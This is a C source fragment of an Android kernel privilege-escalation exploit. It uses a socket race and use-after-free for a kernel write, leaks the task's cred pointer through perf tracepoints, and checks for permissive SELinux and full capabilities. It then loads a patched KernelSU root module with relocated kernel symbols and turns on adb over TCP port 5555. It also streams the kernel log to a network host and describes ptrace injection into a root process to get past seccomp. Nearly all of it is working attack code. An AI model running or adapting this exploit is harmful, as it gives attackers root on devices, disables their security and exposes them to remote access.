    int n_units = nus[(seq * 3 + seq / 8) % 4];
    int nins = build_filter(prog, n_units);

    if (g_nkeep > 28000) {
        logmsg("[!] kept_fds=%d near limit, parking", g_nkeep);
        park_forever("keep fd limit");
    }

    int pairs_made = 0;
    memset(g_guards, -1, sizeof(g_guards));
    g_guard_listener = -1;
    pin_cpu(q_cpu);
    if (guard_establish_all(FULL_GUARD_COUNT, &pairs_made) != 0 || pairs_made < (int)FULL_PRE_GUARD_COUNT) {
        logmsg("[*] guard establish failed made=%d", pairs_made);
        cleanup_guards_abortive(pairs_made);
        drain_spray_sockets();
        return 0;
    }
    int pre_ok = (arm_guards_range(0, FULL_FIRST_DRAIN_COUNT) == 0);
    int rc[4] = { q_cpu, v_cpu, morph_cpu, old_cpu };
    for (unsigned i = 0; i < 4 && pre_ok; i++) {
        unsigned fg = FULL_PRE_GUARD_COUNT - (i + 1U) * FULL_RECLAIM_GUARDS_PER_CPU;
        unsigned eg = fg + FULL_RECLAIM_GUARDS_PER_CPU;
        pin_cpu(rc[i]);
        if (arm_guards_range(fg, eg) != 0) pre_ok = 0;
    }
    pin_cpu(q_cpu);

    unsigned long long pidx = (unsigned long long)g_port_base + seq;
    uint16_t vp = (uint16_t)(2048 + ((2ULL * pidx) % 34000ULL));
    uint16_t qp = vp + 1;

    struct race_res rr;
    int race_rc = run_dual_race(prog, nins, vp, qp, delay_us, 10000ULL, old_cpu, morph_cpu, v_cpu, q_cpu, &rr);

    if (race_rc == 0 && rr.root_gate) {
        logmsg("[%s] ROOT GATE PASS seq=%llu dly=%u nu=%d cpus=%d,%d,%d,%d -> purge write T=%#llx amt=%#x",
               tag, seq, delay_us, n_units, old_cpu, morph_cpu, v_cpu, q_cpu, (unsigned long long)T, amount);
        pin_cpu(q_cpu);
        arm_guards_range(FULL_PRE_GUARD_COUNT, FULL_GUARD_COUNT);
        drain_guards_range(0, FULL_FIRST_DRAIN_COUNT, 0);
        prefill_kmalloc512();

        struct linger ab = { 1, 0 };
        setsockopt(rr.q_fd, SOL_SOCKET, SO_LINGER, &ab, sizeof(ab));
        close(rr.q_fd); rr.q_fd = -1;

        reclaim_reserved_guards(rc);
        pin_cpu(q_cpu);
        int rls = release_target_fclone_slab();
        int sent = spray_opt_all(rc);
        struct sockaddr unspec = { .sa_family = AF_UNSPEC };
        int pr = connect(rr.victim_fd, &unspec, sizeof(unspec));
        logmsg("[%s] PURGE DONE pr=%d opt=%d release=%d", tag, pr, sent, rls);

        keep_fd(rr.victim_fd);
        if (rr.old_fd >= 0) keep_fd(rr.old_fd);
        logmsg("[%s] root_gate purge finished; leaving all guard/victim sockets open and parked", tag);
        return 2;
    }

    keep_fd(rr.victim_fd); keep_fd(rr.q_fd); keep_fd(rr.old_fd);
    if (pre_ok) {
        pin_cpu(q_cpu);
        drain_guards_range(0, FULL_FIRST_DRAIN_COUNT, 0);
        reclaim_reserved_guards(rc);
    }
    cleanup_guards_abortive(pairs_made);
    drain_spray_sockets();
    if (race_rc == 0)
        logmsg("[%s] miss seq=%llu preG=%d pinfl=%d oob=%d rmb=%u rma=%u lbv=%d conn=%d m=%lld v=%lld od=%lld dly=%u nu=%d",
               tag, seq, rr.pre_gate, rr.pinflight, rr.oob_before, rr.rmb, rr.rma, rr.l_before_v, rr.connected,
               rr.m_off_us, rr.v_off_us, rr.od_off_us, delay_us, n_units);
    return 0;
}

typedef int (*check_fn)(void);

/* Runs until first root_gate purge (or max_attempts without root_gate).
   Caller MUST verify target and park forever immediately without touching sockets. */
static int run_until_one_rootgate(uint64_t T, uint32_t amount, check_fn ok, const char *name,
                                  int max_attempts, struct sock_filter *prog) {
    if (ok()) { logmsg("[+] '%s' already OK before start", name); return 1; }
    build_opt_msg(T, amount);
    opt_spray_prepare();
    for (int i = 0; i < max_attempts; i++) {
        int r = one_write_attempt(T, amount, prog, name);
        if (r == 2) {
            int now = ok();
            logmsg("[*] '%s' first root_gate purge done at i=%d; target check now=%d", name, i, now);
            if (!now) {
                logmsg("[-] '%s' write missed after root_gate; parking without retry", name);
                park_forever("root_gate write missed");
            }
            opt_spray_cleanup();
            return 2;
        }
        if (ok()) {
            logmsg("[+] '%s' became OK without root_gate at i=%d", name, i);
            opt_spray_cleanup();
            return 1;
        }
    }
    logmsg("[-] '%s' no root_gate after %d attempts", name, max_attempts);
    return 0;
}

static int check_selinux_perm(void) {
    return read_first_char("/sys/fs/selinux/enforce") == '0';
}
static int check_sig_enforce_off(void) {
    char c = read_first_char("/sys/module/module/parameters/sig_enforce");
    return (c == 'N' || c == '0');
}
static int check_cap_eff(void) {
    unsigned long long c = read_cap_eff();
    return (c & 0xffffffffULL) != 0;
}
static int check_cap_eff_high(void) {
    unsigned long long c = read_cap_eff();
    return ((c >> 32) & 0xffffffffULL) != 0;
}
static int check_cap_eff_full(void) {
    return (read_status_cap("CapEff") & 0xffffffffULL) == 0xffffffffULL;
}
static int check_cap_prm_full(void) {
    return (read_status_cap("CapPrm") & 0xffffffffULL) == 0xffffffffULL;
}
static int check_cap_bnd_full(void) {
    return (read_status_cap("CapBnd") & 0xffffffffULL) == 0xffffffffULL;
}
static int check_never(void) { return 0; }

/* Cred leak via per-task perf_event_open on kmem_cache_alloc */
static long parse_format_offset(const char *text, const char *field_name) {
    const char *p = text;
    while ((p = strstr(p, "field:")) != NULL) {
        const char *semi = strchr(p, ';');
        if (!semi) break;
        char decl[128];
        size_t l = semi - (p + 6);
        if (l >= sizeof(decl)) { p = semi + 1; continue; }
        memcpy(decl, p + 6, l); decl[l] = 0;
        char *name = strrchr(decl, ' ');
        name = name ? name + 1 : decl;
        while (*name == '*') name++;
        if (!strcmp(name, field_name)) {
            const char *nl = strchr(semi, '\n');
            const char *o = strstr(semi, "offset:");
            if (o && nl && o < nl) return atol(o + 7);
        }
        p = semi + 1;
    }
    return -1;
}

static uint64_t leak_self_cred(void) {
    char path[160];
    int f = open(TR "/events/kmem/kmem_cache_alloc/id", O_RDONLY | O_CLOEXEC);
    if (f < 0) { logmsg("[-] cannot open kmem_cache_alloc/id errno=%d", errno); return 0; }
    char b[64] = {0}; ssize_t n = read(f, b, sizeof(b) - 1); close(f);
    if (n <= 0) return 0;
    long tid = atol(b);

    long off_ptr = -1, off_call = -1, off_breq = -1;
    int ff = open(TR "/events/kmem/kmem_cache_alloc/format", O_RDONLY | O_CLOEXEC);
    if (ff >= 0) {
        static char fmtbuf[8192];
        ssize_t fn = read(ff, fmtbuf, sizeof(fmtbuf) - 1);
        close(ff);
        if (fn > 0) { fmtbuf[fn] = 0; off_ptr = parse_format_offset(fmtbuf, "ptr"); off_call = parse_format_offset(fmtbuf, "call_site"); off_breq = parse_format_offset(fmtbuf, "bytes_req"); }
    }
    logmsg("[*] kmem_cache_alloc id=%ld off_ptr=%ld off_call=%ld off_breq=%ld", tid, off_ptr, off_call, off_breq);
    if (off_ptr < 0 || off_call < 0) { off_ptr = 16; off_call = 8; off_breq = 24; }

    struct perf_event_attr a;
    memset(&a, 0, sizeof(a));
    a.type = PERF_TYPE_TRACEPOINT;
    a.size = sizeof(a);
    a.config = (unsigned long long)tid;
    a.sample_period = 1;
    a.sample_type = PERF_SAMPLE_RAW;
    a.disabled = 0;
    a.wakeup_events = 1;

    pin_cpu(0);
    int fd = (int)syscall(__NR_perf_event_open, &a, 0, -1, -1, 0);
    if (fd < 0) { logmsg("[-] perf_event_open errno=%d (%s)", errno, strerror(errno)); return 0; }
    long pg = sysconf(_SC_PAGESIZE);
    size_t mlen = (size_t)pg * (1 + 64);
    void *ring = mmap(NULL, mlen, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
    if (ring == MAP_FAILED) { logmsg("[-] perf mmap failed"); close(fd); return 0; }
    struct perf_event_mmap_page *m = (struct perf_event_mmap_page *)ring;
    ioctl(fd, PERF_EVENT_IOC_RESET, 0);
    ioctl(fd, PERF_EVENT_IOC_ENABLE, 0);
    __sync_synchronize();
    uint64_t h0 = m->data_head;

    /* app-context seccomp kills setreuid/setuid; setresuid(self) is allowed
     * and still allocates a fresh cred through prepare_creds(). */
    int sr = setresuid(getuid(), getuid(), getuid());
    if (sr != 0) logmsg("[-] setresuid errno=%d", errno);
    usleep(20000);
    __sync_synchronize();
    uint64_t h1 = m->data_head;

    uint64_t result = 0, cand_breq = 0, cand_call = 0;
    uint64_t b168_ptr[16], b168_call[16]; int n_b168 = 0;
    int n_samples = 0, n_breq168 = 0;
    uint64_t data_off = m->data_offset, data_sz = m->data_size;
    unsigned char *base = (unsigned char *)ring + data_off;

    uint64_t t = h0;
    while (t < h1) {
        struct perf_event_header h;
        uint64_t pos = t % data_sz;
        for (size_t k = 0; k < sizeof(h); k++) {
            ((unsigned char *)&h)[k] = base[(pos + k) % data_sz];
        }
        if (h.size < 8 || h.size > 65536) break;
        if (h.type == PERF_RECORD_SAMPLE) {
            unsigned char rec[512];
            size_t rsz = h.size < sizeof(rec) ? h.size : sizeof(rec);
            for (size_t k = 8; k < rsz; k++) rec[k - 8] = base[(pos + k) % data_sz];
            if (h.size >= 8 + 4) {
                uint32_t rawsz = *(uint32_t *)(rec + 0);
                if (rawsz >= 40 && rawsz <= h.size - 12) {
                    unsigned char *raw = rec + 4;
                    uint64_t ptr = *(uint64_t *)(raw + off_ptr);
                    uint64_t call = *(uint64_t *)(raw + off_call);
                    uint64_t breq = off_breq >= 0 ? *(uint64_t *)(raw + off_breq) : 0;
                    n_samples++;
                    if (breq == 168 || breq == 192) {
                        n_breq168++;
                        if (n_b168 < 16) { b168_ptr[n_b168] = ptr; b168_call[n_b168] = call; n_b168++; }
                    }
                    if (call >= g_ktext + OFF_PREPARE_CREDS && call < g_ktext + OFF_PREPARE_CREDS_END) {
                        result = ptr; cand_breq = breq; cand_call = call;
                    }
                }
            }
        }
        t += h.size;
    }
    ioctl(fd, PERF_EVENT_IOC_DISABLE, 0);
    m->data_tail = h1;
    munmap(ring, mlen);
    close(fd);
    logmsg("[*] cred leak samples=%d breq168/192=%d matched_ptr=%#llx breq=%llu call_off=%#llx",
           n_samples, n_breq168, (unsigned long long)result, (unsigned long long)cand_breq,
           (unsigned long long)(cand_call ? cand_call - g_ktext : 0));
    for (int i = 0; i < n_b168; i++)
        logmsg("[*] cred cand[%d] ptr=%#llx call_off=%#llx", i, (unsigned long long)b168_ptr[i], (unsigned long long)(b168_call[i] - g_ktext));
    if (result) {
        if ((result >> 48) != 0xffffULL || (result & 7ULL) != 0) {
            logmsg("[-] cred candidate failed sanity check (%#llx), refusing to write!", (unsigned long long)result);
            return 0;
        }
    }
    return result;
}

static int mkdir_p(const char *path, mode_t mode) {
    if (mkdir(path, mode) != 0 && errno != EEXIST) return -1;
    chmod(path, mode);
    return 0;
}

static int copy_file(const char *src, const char *dst, mode_t mode) {
    int in = open(src, O_RDONLY | O_CLOEXEC);
    if (in < 0) { logmsg("[-] copy open src %s errno=%d", src, errno); return -1; }
    int out = open(dst, O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, mode);
    if (out < 0) { logmsg("[-] copy open dst %s errno=%d", dst, errno); close(in); return -1; }
    char buf[65536];
    ssize_t r;
    int err = 0;
    while ((r = read(in, buf, sizeof(buf))) > 0) {
        char *p = buf; ssize_t left = r;
        while (left > 0) {
            ssize_t w = write(out, p, (size_t)left);
            if (w < 0) { if (errno == EINTR) continue; err = errno; break; }
            p += w; left -= w;
        }
        if (err) break;
    }
    if (r < 0) err = errno;
    close(in); close(out);
    chmod(dst, mode);
    if (err) { logmsg("[-] copy %s failed errno=%d", dst, err); return -1; }
    return 0;
}

static void dump_self_info(const char *tag) {
    unsigned long long ce = read_cap_eff();
    char ctx[128] = {0};
    int fd = open("/proc/self/attr/current", O_RDONLY | O_CLOEXEC);
    if (fd >= 0) { ssize_t n = read(fd, ctx, sizeof(ctx) - 1); if (n > 0) ctx[n] = 0; close(fd); }
    logmsg("[%s] uid=%d euid=%d CapEff=%#llx ctx=%s selinux_enforce=%c", tag, getuid(), geteuid(),
           ce, ctx, read_first_char("/sys/fs/selinux/enforce"));
}

static int file_contains(const char *path, const char *needle, char *outbuf, size_t outsz) {
    int fd = open(path, O_RDONLY | O_CLOEXEC);
    if (fd < 0) return -1;
    static char b[131072];
    ssize_t n = read(fd, b, sizeof(b) - 1);
    close(fd);
    if (n < 0) return -1;
    b[n] = 0;
    if (outbuf && outsz) { snprintf(outbuf, outsz, "%s", b); }
    return strstr(b, needle) ? 1 : 0;
}

static void read_and_log_dmesg(void) {
    static char kb[1 << 20];
    int n = klogctl(3, kb, sizeof(kb) - 1);
    if (n < 0) { logmsg("[-] klogctl failed errno=%d", errno); return; }
    kb[n] = 0;
    write_marker("dmesg_after_load.txt", kb);
    /* Log last few lines mentioning ksu / selinux / module */
    char *save = NULL;
    int cnt = 0;
    char *line = strtok_r(kb, "\n", &save);
    char *keep[400]; int nk = 0;
    for (; line && cnt < 50000; line = strtok_r(NULL, "\n", &save)) {
        cnt++;
        if (strstr(line, "KernelSU") || strstr(line, "kernelsu") || strstr(line, "ksu") ||
            strstr(line, "SELinux") || strstr(line, "selinux") || strstr(line, "module")) {
            if (nk < 400) keep[nk++] = line;
        }
    }
    int start = nk > 60 ? nk - 60 : 0;
    for (int i = start; i < nk; i++) logmsg("[dmesg] %s", keep[i]);
}

static void kstream_out(int sockfd, int ffd, const char *buf, int n) {
    if (ffd >= 0) { ssize_t w = write(ffd, buf, n); (void)w; fdatasync(ffd); }
    if (sockfd >= 0) {
        int off = 0;
        while (off < n) {
            ssize_t w = send(sockfd, buf + off, n - off, MSG_NOSIGNAL | MSG_DONTWAIT);
            if (w <= 0) break;
            off += w;
        }
    }
}

static void *klog_streamer_thread(void *arg) {
    (void)arg;
    cpu_set_t cs; CPU_ZERO(&cs); CPU_SET(0, &cs); sched_setaffinity(0, sizeof(cs), &cs);
    char lpath[160];
    snprintf(lpath, sizeof(lpath), "%s/kmsg_stream_live.log", g_work);
    int ffd = open(lpath, O_WRONLY | O_CREAT | O_APPEND | O_CLOEXEC, 0666);
    int sockfd = -1;
    int s = socket(AF_INET, SOCK_STREAM | SOCK_NONBLOCK | SOCK_CLOEXEC, 0);
    if (s >= 0) {
        const char *hosts[2] = { "127.0.0.1", "10.0.0.1" }; /* klog TCP receiver: localhost via adb reverse, then a LAN host (edit for your network) */
        for (int hi = 0; hi < 2 && sockfd < 0; hi++) {
            struct sockaddr_in sa = {0};
            sa.sin_family = AF_INET;
            sa.sin_port = htons(39393);
            inet_pton(AF_INET, hosts[hi], &sa.sin_addr);
            int r = connect(s, (struct sockaddr *)&sa, sizeof(sa));
            if (r != 0 && errno == EINPROGRESS) {
                struct pollfd p = { .fd = s, .events = POLLOUT };
                if (poll(&p, 1, 1500) > 0) {
                    int err = 0; socklen_t el = sizeof(err);
                    getsockopt(s, SOL_SOCKET, SO_ERROR, &err, &el);
                    if (err == 0) sockfd = s;
                }
            } else if (r == 0) sockfd = s;
            if (sockfd < 0) close(s);
            if (sockfd < 0 && hi == 0) {
                s = socket(AF_INET, SOCK_STREAM | SOCK_NONBLOCK | SOCK_CLOEXEC, 0);
                if (s < 0) break;
            }
        }
    }
    const char *hello = "=== klog streamer started (CAP_SYSLOG check) ===\n";
    kstream_out(sockfd, ffd, hello, (int)strlen(hello));

    static char b0[262144];
    int n0 = klogctl(3, b0, sizeof(b0) - 1);
    if (n0 > 0) {
        kstream_out(sockfd, ffd, "\n=== baseline klogctl(3) ===\n", 26);
        kstream_out(sockfd, ffd, b0, n0);
        kstream_out(sockfd, ffd, "\n=== baseline end ===\n", 21);
    } else {
        char eb[128]; int m = snprintf(eb, sizeof(eb), "\nklogctl(3) failed n=%d errno=%d\n", n0, errno);
        kstream_out(sockfd, ffd, eb, m);
    }

    static char buf[32768];
    for (;;) {
        int n = klogctl(2, buf, sizeof(buf));
        if (n > 0) {
            kstream_out(sockfd, ffd, buf, n);
        } else {
            int e = errno;
            if (e != EINTR) {
                char eb[128]; int m = snprintf(eb, sizeof(eb), "\nklogctl(2) err=%d\n", e);
                kstream_out(sockfd, ffd, eb, m);
            }
            usleep(10000);
        }
    }
    return NULL;
}

static void start_klog_streamer(void) {
    pthread_t th;
    if (pthread_create(&th, NULL, klog_streamer_thread, NULL) == 0)
        pthread_detach(th);
}

static pid_t g_main_tid = 0;
static volatile int g_stack_poll_on = 0;

static void *stack_poller_thread(void *arg) {
    (void)arg;
    cpu_set_t cs; CPU_ZERO(&cs); CPU_SET(1, &cs); sched_setaffinity(0, sizeof(cs), &cs);
    char spath[96], ppath[96], wpath[96];
    snprintf(spath, sizeof(spath), "/proc/self/task/%d/stack", g_main_tid);
    snprintf(ppath, sizeof(ppath), "/proc/self/task/%d/syscall", g_main_tid);
    snprintf(wpath, sizeof(wpath), "/proc/self/task/%d/wchan", g_main_tid);
    int sfd = open(spath, O_RDONLY | O_CLOEXEC);
    int pfd = open(ppath, O_RDONLY | O_CLOEXEC);
    logmsg("[stkpoll] started tid=%d sfd=%d (err=%d) pfd=%d (err=%d)", g_main_tid, sfd, sfd < 0 ? errno : 0, pfd, pfd < 0 ? errno : 0);
    char last[8192]; last[0] = 0;
    uint64_t last_write = 0;
    while (g_stack_poll_on) {
        char cur[8192]; cur[0] = 0;
        if (sfd < 0) sfd = open(spath, O_RDONLY | O_CLOEXEC);
        if (sfd >= 0) {
            lseek(sfd, 0, SEEK_SET);
            ssize_t n = read(sfd, cur, sizeof(cur) - 1);
            if (n > 0) cur[n] = 0; else cur[0] = 0;
        }
        char wch[128] = {0};
        int wfd = open(wpath, O_RDONLY | O_CLOEXEC);
        if (wfd >= 0) { ssize_t wn = read(wfd, wch, sizeof(wch) - 1); if (wn > 0) wch[wn] = 0; close(wfd); }
        char sysb[512] = {0};
        if (pfd < 0) pfd = open(ppath, O_RDONLY | O_CLOEXEC);
        if (pfd >= 0) { lseek(pfd, 0, SEEK_SET); ssize_t sn = read(pfd, sysb, sizeof(sysb) - 1); if (sn > 0) sysb[sn] = 0; }
        char combo[9000];
        int cn = snprintf(combo, sizeof(combo), "wchan=%s syscall=%s stack:\n%s", wch, sysb, cur);
        uint64_t t = now_ns();
        if (strcmp(combo, last) != 0 || t - last_write > 2000000000ULL) {
            logmsg("[stkpoll]\n%s", combo);
            strncpy(last, combo, sizeof(last) - 1); last[sizeof(last) - 1] = 0;
            last_write = t;
        }
        usleep(50000);
    }
    if (sfd >= 0) close(sfd);
    if (pfd >= 0) close(pfd);
    return NULL;
}

static void start_stack_poller(void) {
    g_main_tid = (pid_t)syscall(SYS_gettid);
    g_stack_poll_on = 1;
    pthread_t th;
    if (pthread_create(&th, NULL, stack_poller_thread, NULL) == 0)
        pthread_detach(th);
}

static void ksu_handoff(void) {
    logmsg("[*] ==== entering KSU handoff ====");
    harden_park_process("handoff");
    dump_self_info("pre-handoff");

    /* Restore pid_max to standard 32768 via CAP_DAC_OVERRIDE before KSU load */
    errno = 0;
    int pw = wf("/proc/sys/kernel/pid_max", "32768\n");
    logmsg("[*] restore pid_max write ret=%d errno=%d now=%ld", pw, errno, read_pid_max());

    mkdir_p("/data/adb", 0755);
    mkdir_p("/data/adb/ksu", 0755);
    mkdir_p("/data/adb/ksu/lib", 0755);
    mkdir_p("/data/adb/ksu/bin", 0755);
    mkdir_p("/data/adb/modules", 0755);

    const char *ko_dst = "/data/adb/ksu/lib/android12-4.19_kernelsu.ko";
    int rc1 = copy_file(workf("ksu-patched.ko"), ko_dst, 0644);
    int rc2 = copy_file(workf("ksud-official"), "/data/adb/ksud.new", 0755);
    int rr = rc2 == 0 ? rename("/data/adb/ksud.new", "/data/adb/ksud") : -1;
    chmod("/data/adb/ksud", 0755);
    logmsg("[*] copy ko=%d ksud=%d rename_ksud=%d (errno=%d)", rc1, rc2, rr, errno);
    if (rc1 != 0 || rr != 0) {
        write_marker("p2_fail", "copy failed\n");
        park_forever("ksu file copy failed");
    }

    unlink("/data/adb/ksu/bin/su");
    int sl1 = symlink("/data/adb/ksud", "/data/adb/ksu/bin/su");
    unlink("/data/adb/ksu/bin/ksud");
    int sl2 = symlink("/data/adb/ksud", "/data/adb/ksu/bin/ksud");
    logmsg("[*] symlinks su=%d ksud=%d", sl1, sl2);
    sync();

    int ko_fd = open(ko_dst, O_RDONLY | O_CLOEXEC);
    int orig_cll = 4;
    FILE *kf = fopen("/proc/sys/kernel/printk", "r");
    if (kf) { if (fscanf(kf, "%d", &orig_cll) != 1) orig_cll = 4; fclose(kf); }
    if (orig_cll < 1 || orig_cll > 8) orig_cll = 4;
    errno = 0;
    int klrc = klogctl(8, NULL, 1);
    logmsg("[*] opening ko_fd=%d, set console_loglevel=1 rc=%d errno=%d orig=%d, calling finit_module...", ko_fd, klrc, klrc < 0 ? errno : 0, orig_cll);
    start_stack_poller();
    usleep(200000);
    int frc = (int)syscall(SYS_finit_module, ko_fd, "allow_shell=1", 0);
    int ferr = errno;
    int klrc2 = klogctl(8, NULL, orig_cll);
    logmsg("[*] restore console_loglevel=%d rc=%d", orig_cll, klrc2);
    g_stack_poll_on = 0;
    logmsg("[*] finit_module rc=%d errno=%d (%s)", frc, ferr, strerror(ferr));
    if (ko_fd >= 0) close(ko_fd);

    char modbuf[2048] = {0};
    int has_mod = file_contains("/proc/modules", "kernelsu", modbuf, sizeof(modbuf));
    logmsg("[*] after finit_module: has_kernelsu_in_modules=%d", has_mod);
    dump_self_info("post-finit");
    if (frc == 0) {
        const char *props[][2] = {
            {"persist.adb.tcp.port", "5555"},
            {"service.adb.tcp.port", "5555"},
        };
        for (int i = 0; i < 2; i++) {
            pid_t sp = fork();
            if (sp == 0) {
                execl("/system/bin/setprop", "setprop", props[i][0], props[i][1], (char *)NULL);
                _exit(127);
            }
            if (sp > 0) {
                uint64_t d = now_ns() + 5000000000ULL;
                while (now_ns() < d) {
                    if (waitpid(sp, NULL, WNOHANG) == sp) break;
                    usleep(20000);
                }
            }
        }
        const char *skeys[][1] = { {"adb_enabled"} };
        for (int i = 0; i < 1; i++) {
            pid_t sp = fork();
            if (sp == 0) {
                execl("/system/bin/settings", "settings", "put", "global", skeys[i][0], "1", (char *)NULL);
                _exit(127);
            }
            if (sp > 0) {
                uint64_t d = now_ns() + 10000000000ULL;
                while (now_ns() < d) {
                    if (waitpid(sp, NULL, WNOHANG) == sp) break;
                    usleep(50000);
                }
            }
        }
        sync(); sync();
        logmsg("[*] persisted adb props & adb_enabled/adb_wifi_enabled=1 and sync checkpoint");
    }

    read_and_log_dmesg();

    /* Test su from a forked child */
    pid_t cp = fork();
    if (cp == 0) {
        int ofd = open(workf("su_child.log"), O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, 0666);
        if (ofd >= 0) { dup2(ofd, 1); dup2(ofd, 2); if (ofd > 2) close(ofd); }
        execl("/system/bin/su", "su", "-c", "id; cat /proc/self/attr/current; getenforce; ls -la /data/adb/ksud", (char *)NULL);
        _exit(127);
    }
    int st = 0;
    uint64_t dl = now_ns() + 8000000000ULL;
    pid_t w = 0;
    while (now_ns() < dl) {
        w = waitpid(cp, &st, WNOHANG);
        if (w == cp) break;
        usleep(20000);
    }
    if (w != cp) { logmsg("[-] su child timed out, killing"); kill(cp, SIGKILL); waitpid(cp, &st, 0); }
    char subuf[4096] = {0};
    file_contains(workf("su_child.log"), "\n", subuf, sizeof(subuf));
    logmsg("[*] su child exited wait=%d status=%d log:\n%s", w, st, subuf);

    char donebuf[512];
    snprintf(donebuf, sizeof(donebuf), "finit_rc=%d finit_err=%d has_mod=%d uid=%d su_status=%d\n",
             frc, ferr, has_mod, getuid(), st);
    write_marker("p2_done", donebuf);
    sync(); sync();
    park_forever("p2 done");
}


/* Non-exported kernel symbols used by kernelsu.ko; the module was built against
 * the 4.19 source tree and needs these 28 SHN_UNDEF entries rewritten to
 * SHN_ABS with link_va + slide before finit_module(). */
struct cph_reloc_sym { const char *name; uint64_t link_va; };
static const struct cph_reloc_sym g_cph_reloc_syms[] = {
    { "__arm64_sys_close", 0xffffff80082d69f0ULL },
    { "__set_fixmap", 0xffffff80080ab578ULL },
    { "alloc_uid", 0xffffff80080d10b0ULL },
    { "avc_has_perm", 0xffffff80084eea08ULL },
    { "avc_ss_reset", 0xffffff80084edae0ULL },
    { "avtab_insert_nonunique", 0xffffff8008501738ULL },
    { "avtab_search_node", 0xffffff8008501be0ULL },
    { "avtab_search_node_next", 0xffffff8008501d60ULL },
    { "change_pid", 0xffffff80080e9488ULL },
    { "ebitmap_get_bit", 0xffffff80084ff7e8ULL },
    { "ebitmap_set_bit", 0xffffff80084ff850ULL },
    { "ext4_unregister_sysfs", 0xffffff80083f76f0ULL },
    { "find_task_by_vpid", 0xffffff80080e9638ULL },
    { "free_uid", 0xffffff80080d0ff8ULL },
    { "fsnotify_add_mark", 0xffffff80083375a0ULL },
    { "fsnotify_alloc_group", 0xffffff8008336840ULL },
    { "fsnotify_destroy_group", 0xffffff8008336620ULL },
    { "fsnotify_destroy_mark", 0xffffff8008337090ULL },
    { "fsnotify_init_mark", 0xffffff8008337aa0ULL },
    { "fsnotify_put_mark", 0xffffff8008336ab8ULL },
    { "get_task_cred", 0xffffff80080ef610ULL },
    { "hashtab_insert", 0xffffff80085000f8ULL },
    { "hashtab_search", 0xffffff8008500240ULL },
    { "init_mm", 0xffffff800a5524e0ULL },
    { "kallsyms_lookup", 0xffffff80081a17c8ULL },
    { "kallsyms_lookup_name", 0xffffff80081a12f0ULL },
    { "kallsyms_lookup_size_offset", 0xffffff80081a15c0ULL },
    { "policydb_destroy", 0xffffff80085029b8ULL },
    { "policydb_load_isids", 0xffffff8008502f18ULL },
    { "policydb_read", 0xffffff8008503200ULL },
    { "policydb_write", 0xffffff8008504bf8ULL },
    { "selinux_state", 0xffffff800ad2a000ULL },
    { "selinux_status_update_policyload", 0xffffff8008510880ULL },
    { "selnl_notify_policyload", 0xffffff80084fe278ULL },
    { "strncpy_from_unsafe_user", 0xffffff8008245458ULL },
    { "task_work_add", 0xffffff80080e9b88ULL },
    { "tasklist_lock", 0xffffff800a505040ULL },
};
#define CPH_RELOC_COUNT 37

static int cph_relocate_ko(const char *src, const char *dst, uint64_t slide) {
    int in = open(src, O_RDONLY | O_CLOEXEC);
    if (in < 0) { logmsg("[-] ko open src %s errno=%d", src, errno); return -1; }
    struct stat st;
    if (fstat(in, &st) != 0 || st.st_size < (off_t)sizeof(Elf64_Ehdr)) { close(in); return -1; }
    size_t sz = (size_t)st.st_size;
    unsigned char *buf = malloc(sz);
    if (!buf) { close(in); return -1; }
    size_t got = 0;
    while (got < sz) {
        ssize_t r = read(in, buf + got, sz - got);
        if (r <= 0) break;
        got += (size_t)r;
    }
    close(in);
    if (got != sz) { free(buf); logmsg("[-] ko read short %zu/%zu", got, sz); return -1; }
    Elf64_Ehdr *eh = (Elf64_Ehdr *)buf;
    if (memcmp(eh->e_ident, ELFMAG, SELFMAG) != 0 || eh->e_ident[EI_CLASS] != ELFCLASS64) {
        free(buf); logmsg("[-] ko not ELF64"); return -1;
    }
    if (eh->e_shoff == 0 || eh->e_shnum == 0 || eh->e_shoff + (uint64_t)eh->e_shnum * eh->e_shentsize > sz) {
        free(buf); logmsg("[-] ko bad section header table"); return -1;
    }
    Elf64_Shdr *sh = (Elf64_Shdr *)(buf + eh->e_shoff);
    int sym_idx = -1;
    for (int i = 0; i < eh->e_shnum; i++) {
        if (sh[i].sh_type == SHT_SYMTAB) { sym_idx = i; break; }
    }
    if (sym_idx < 0) { free(buf); logmsg("[-] ko no symtab"); return -1; }
    Elf64_Shdr *symsh = &sh[sym_idx];
    if (symsh->sh_link >= eh->e_shnum) { free(buf); return -1; }
    Elf64_Shdr *strsh = &sh[symsh->sh_link];
    if (symsh->sh_offset + symsh->sh_size > sz || strsh->sh_offset + strsh->sh_size > sz) { free(buf); return -1; }
    size_t nent = symsh->sh_size / (symsh->sh_entsize ? symsh->sh_entsize : sizeof(Elf64_Sym));
    int patched = 0;
    for (size_t i = 0; i < nent; i++) {
        Elf64_Sym *sym = (Elf64_Sym *)(buf + symsh->sh_offset + i * (symsh->sh_entsize ? symsh->sh_entsize : sizeof(Elf64_Sym)));
        if (sym->st_shndx != SHN_UNDEF || sym->st_name >= strsh->sh_size) continue;
        const char *nm = (const char *)(buf + strsh->sh_offset + sym->st_name);
        if (memchr(nm, 0, strsh->sh_size - sym->st_name) == NULL) continue;
        for (size_t k = 0; k < CPH_RELOC_COUNT; k++) {
            if (strcmp(nm, g_cph_reloc_syms[k].name) == 0) {
                sym->st_shndx = SHN_ABS;
                sym->st_value = g_cph_reloc_syms[k].link_va + slide;
                patched++;
                break;
            }
        }
    }
    int out = open(dst, O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, 0644);
    if (out < 0) { free(buf); logmsg("[-] ko open dst %s errno=%d", dst, errno); return -1; }
    size_t wr = 0;
    while (wr < sz) {
        ssize_t w = write(out, buf + wr, sz - wr);
        if (w <= 0) break;
        wr += (size_t)w;
    }
    close(out);
    free(buf);
    logmsg("[cph] ko reloc src=%s dst=%s patched=%d/%zu size=%zu", src, dst, patched, CPH_RELOC_COUNT, sz);
    return patched == (int)CPH_RELOC_COUNT ? 0 : -1;
}


/* ================= app-context LKM load via ptrace ========================
 * untrusted_app seccomp (mode 2) kills finit_module/init_module/mount/
 * klogctl with SIGSYS, and the filter survives execve. After the UAF chain
 * the worker is uid 0 with full caps in permissive SELinux, so it can attach
 * to a root process that runs without seccomp (Seccomp: 0) and inject
 * openat()+finit_module()+close() into one of its threads, then detach.
 * The target keeps running untouched (registers are restored).
 */
#ifndef NT_PRSTATUS
#define NT_PRSTATUS 1
#endif
#ifndef PTRACE_GETREGSET
#define PTRACE_GETREGSET 0x4204
#define PTRACE_SETREGSET 0x4205
#endif
